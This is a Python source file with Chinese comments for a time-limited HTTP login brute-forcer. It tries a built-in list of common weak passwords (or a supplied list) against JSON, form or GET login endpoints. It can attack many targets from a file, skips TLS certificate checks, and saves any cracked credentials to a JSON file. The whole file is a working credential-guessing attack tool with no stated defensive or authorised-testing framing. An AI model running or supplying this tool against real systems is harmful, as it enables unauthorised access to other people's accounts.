"""
_brute_runner.py — 限时密码爆破（5min硬超时，异步不阻塞）

用法:
  python _brute_runner.py http://target/api/login --user admin --passlist "admin,123456,password"
  python _brute_runner.py http://target/api/login --user admin --passfile passwords.txt
  python _brute_runner.py http://target/login --method form --user user --passlist "admin,123456"
  python _brute_runner.py --targets targets.txt   # 批量

产出:
  _brute_results.json — 找到的密码（主线程读取）
  5分钟自动超时，不管有没有结果都写文件
  os.system('start') 弹窗运行，0阻塞
"""
import os, sys, json, time, socket, ssl, subprocess
from datetime import datetime
from urllib.parse import urlparse

BASE = os.path.dirname(os.path.abspath(__file__))
RESULT_FILE = os.path.join(BASE, "_brute_results.json")
TIMEOUT = 300  # 5分钟硬超时

DEFAULT_PASSWORDS = [
    "admin", "123456", "admin123", "password", "admin123456", "12345678",
    "111111", "000000", "666666", "888888", "abc123", "123123",
    "admin888", "admin@123", "Admin123", "admin!@#", "test", "test123",
    "root", "guest", "user", "manager", "system", "passw0rd", "P@ssw0rd",
    "admin2023", "admin2024", "admin2025", "admin2026",
]

def http_login(url, username, password, method="json"):
    """发一次登录请求，返回 True/False"""
    try:
        if method == "json":
            body = json.dumps({"username": username, "password": password})
            headers = "Content-Type: application/json\r\n"
        elif method == "form":
            body = f"username={username}&password={password}"
            headers = "Content-Type: application/x-www-form-urlencoded\r\n"
        elif method == "get":
            url = f"{url}?username={username}&password={password}"
            body = ""
            headers = ""
        else:
            body = f"username={username}&password={password}"
            headers = "Content-Type: application/x-www-form-urlencoded\r\n"

        u = urlparse(url)
        host = u.hostname
        port = u.port or (443 if u.scheme == 'https' else 80)
        path = u.path or "/"

        if body:
            req = f"POST {path} HTTP/1.0\r\nHost: {host}\r\n{headers}Content-Length: {len(body)}\r\n\r\n{body}"
        else:
            req = f"GET {path} HTTP/1.0\r\nHost: {host}\r\n\r\n"

        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        if u.scheme == 'https':
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)
        s.connect((host, port))
        s.sendall(req.encode())
        resp = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            resp += chunk
            if b"\r\n\r\n" in resp:
                # 拿到响应头就够，不继续读body（避免卡住）
                break
        s.close()

        resp_str = resp.decode('utf-8', errors='replace').lower()
        # 判断成功: 不含常见失败关键词就算可能成功
        fail_keywords = ['密码错误', '用户名错误', '登录失败', 'invalid', 'unauthorized',
                         '密码不正确', '请登录', 'token错误', '解析token失败', '401']
        for kw in fail_keywords:
            if kw in resp_str:
                return False, resp[:200]
        # 有 200 且不包含失败关键词 => 可能成功
        if '200' in resp_str.split('\r\n')[0]:
            return True, resp[:300]
        return False, resp[:200]
    except Exception as e:
        return False, str(e)[:100]


def main():
    import argparse
    parser = argparse.ArgumentParser(description='限时密码爆破(5min)')
    parser.add_argument('url', nargs='?', help='目标URL')
    parser.add_argument('--user', default='admin', help='用户名')
    parser.add_argument('--passlist', help='密码列表(逗号分隔)')
    parser.add_argument('--passfile', help='密码文件')
    parser.add_argument('--method', default='json', choices=['json', 'form', 'get'])
    parser.add_argument('--timeout', type=int, default=TIMEOUT, help='超时秒数')
    parser.add_argument('--targets', help='批量目标文件(每行一个URL)')
    args = parser.parse_args()

    # 密码列表
    if args.passlist:
        passwords = [p.strip() for p in args.passlist.split(',') if p.strip()]
    elif args.passfile:
        with open(args.passfile, 'r') as f:
            passwords = [l.strip() for l in f if l.strip()]
    else:
        passwords = DEFAULT_PASSWORDS

    # 目标列表
    if args.targets:
        with open(args.targets, 'r') as f:
            targets = [(l.strip(), args.user, args.method) for l in f if l.strip()]
    elif args.url:
        targets = [(args.url, args.user, args.method)]
    else:
        targets = []

    if not targets:
        print("[brute] 无目标")
        return

    start_ts = time.time()
    results = {"started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
               "timeout": args.timeout, "targets": [], "found": []}

    for url, user, method in targets:
        target_result = {"url": url, "user": user, "method": method,
                         "attempts": 0, "found": False, "password": "", "error": ""}
        print(f"[brute] {url} ({user}) 开始...")

        for pwd in passwords:
            elapsed = time.time() - start_ts
            if elapsed >= args.timeout:
                print(f"  [brute] 超时 {args.timeout}s，停止")
                target_result["error"] = f"timeout after {int(elapsed)}s"
                break

            ok, resp = http_login(url, user, pwd, method)
            target_result["attempts"] += 1

            if ok and len(resp) > 10:
                target_result["found"] = True
                target_result["password"] = pwd
                target_result["response"] = resp.decode() if isinstance(resp, bytes) else str(resp)[:200]
                results["found"].append({"url": url, "user": user, "password": pwd})
                print(f"  >>> FOUND: {user}/{pwd}")
                # 找到就停这个目标
                break

            if target_result["attempts"] % 10 == 0:
                print(f"  [{target_result['attempts']}/{len(passwords)}] 已试{target_result['attempts']}组...")

        results["targets"].append(target_result)

    results["elapsed"] = int(time.time() - start_ts)
    results["all_done"] = time.time() - start_ts < args.timeout

    with open(RESULT_FILE, 'w', encoding='utf-8') as f:
        json.dump(results, f, indent=2, ensure_ascii=False)

    found = len(results["found"])
    print(f"\n[brute] 完成 ({results['elapsed']}s)")
    print(f"[brute] 找到: {found} 个密码")
    if found:
        for f in results["found"]:
            print(f"  {f['url']} -> {f['user']}/{f['password']}")
    print(f"[brute] 结果写入: {RESULT_FILE}")


if __name__ == '__main__':
    main()
